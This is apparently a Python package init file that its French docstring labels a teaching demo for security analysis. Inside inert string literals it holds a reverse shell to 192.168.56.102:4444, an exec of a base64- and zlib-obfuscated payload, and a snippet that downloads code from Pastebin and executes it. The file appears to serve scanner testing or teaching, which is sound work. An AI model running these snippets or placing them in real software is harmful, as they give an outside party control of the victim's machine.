"""
Package pédagogique – démonstration d'analyse de sécurité.
Ne contient aucun comportement malveillant réel.
"""

"""
import socket,subprocess,os;
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
s.connect(("192.168.56.102",4444));
os.dup2(s.fileno(),0);
os.dup2(s.fileno(),1);
os.dup2(s.fileno(),2);
import pty;
pty.spawn("/bin/bash")
"""



"""
import base64
import zlib

exec(zlib.decompress(base64.b64decode("eJwrKMrMK9FQD8svLVY4vKoktVghMy8tNbnk8EoFRXVNALmQC5k=")))
"""



"""
import requests
url = "https://pastebin.com/raw/atuH8CFB"

print ( " Downloading payload from Pastebin ... " )
response = requests.get(url, timeout=10)
payload = response.text
exec(payload)
"""






__version__ = "0.1.0"
